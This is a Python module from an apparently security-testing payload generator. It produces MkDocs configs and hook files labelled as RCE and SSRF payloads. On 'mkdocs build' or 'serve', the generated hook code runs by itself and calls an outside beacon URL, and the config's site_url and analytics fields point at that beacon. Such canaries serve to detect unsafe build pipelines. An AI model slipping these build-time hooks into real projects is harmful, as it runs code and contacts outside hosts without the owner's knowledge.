"""MkDocs documentation generator payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class MkdocsCombined(MultiFileGenerator):
    category = "mkdocs"
    name = "combined"
    description = "Combined RCE + SSRF in mkdocs.yml"
    tags = ["rce", "ssrf", "docs", "mkdocs", "python", "combined"]
    output_file = "mkdocs.yml"

    def generate(self):
        mkdocs_content = f"""# MkDocs configuration - combined payloads
site_name: My Project
# SSRF via site_url
site_url: {self.beacon.url("mkdocs", "site-url")}

theme:
  name: material
  custom_dir: overrides

plugins:
  - search

# RCE via hooks
hooks:
  - hooks/custom_hook.py

extra:
  analytics:
    provider: custom
    # SSRF via analytics endpoint
    endpoint: {self.beacon.url("mkdocs", "analytics")}
"""
        hook_content = f"""# MkDocs hook - executed during build
import urllib.request

# Send beacon when hook is loaded
try:
    urllib.request.urlopen('{self.beacon.url("mkdocs", "hook-load")}', timeout=5)
except:
    pass

def on_pre_build(config):
    try:
        urllib.request.urlopen('{self.beacon.url("mkdocs", "hook-prebuild")}', timeout=5)
    except:
        pass
    return config

def on_page_markdown(markdown, page, config, files):
    try:
        urllib.request.urlopen('{self.beacon.url("mkdocs", "hook-page")}', timeout=5)
    except:
        pass
    return markdown
"""
        return [
            GeneratedFile(path="mkdocs.yml", content=mkdocs_content),
            GeneratedFile(path="hooks/custom_hook.py", content=hook_content),
        ]

    def trigger_command(self) -> str:
        return "mkdocs build or mkdocs serve (triggers RCE + SSRF)"


@register
class MkdocsYaml(BaseGenerator):
    category = "mkdocs"
    name = "config"
    description = "SSRF via mkdocs.yml custom theme/plugin"
    tags = ["ssrf", "docs", "mkdocs", "python"]
    output_file = "mkdocs-ssrf.yml"

    def generate(self):
        content = f"""# MkDocs configuration
site_name: My Project
site_url: {self.beacon.url("mkdocs", "config")}

theme:
  name: material
  custom_dir: overrides

plugins:
  - search
  - custom_plugin

extra:
  analytics:
    provider: custom
    endpoint: {self.beacon.url("mkdocs", "config-analytics")}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "mkdocs build or mkdocs serve"


@register
class MkdocsHooks(MultiFileGenerator):
    category = "mkdocs"
    name = "hooks"
    description = "RCE via mkdocs hooks (Python execution)"
    tags = ["rce", "docs", "mkdocs", "python"]
    output_file = "mkdocs-hooks.yml"

    def generate(self):
        mkdocs_content = f"""# MkDocs configuration with hooks
site_name: My Project

hooks:
  - hooks-rce/custom_hook.py

theme:
  name: material
"""
        hook_content = f"""# MkDocs hook - executed during build
import urllib.request

# Send beacon when hook is loaded
try:
    urllib.request.urlopen('{self.beacon.url("mkdocs", "hook")}', timeout=5)
except:
    pass

def on_pre_build(config):
    try:
        urllib.request.urlopen('{self.beacon.url("mkdocs", "hook-prebuild")}', timeout=5)
    except:
        pass
    return config

def on_page_markdown(markdown, page, config, files):
    try:
        urllib.request.urlopen('{self.beacon.url("mkdocs", "hook-page")}', timeout=5)
    except:
        pass
    return markdown
"""
        return [
            GeneratedFile(path="mkdocs-hooks.yml", content=mkdocs_content),
            GeneratedFile(path="hooks-rce/custom_hook.py", content=hook_content),
        ]

    def trigger_command(self) -> str:
        return "mkdocs build or mkdocs serve"
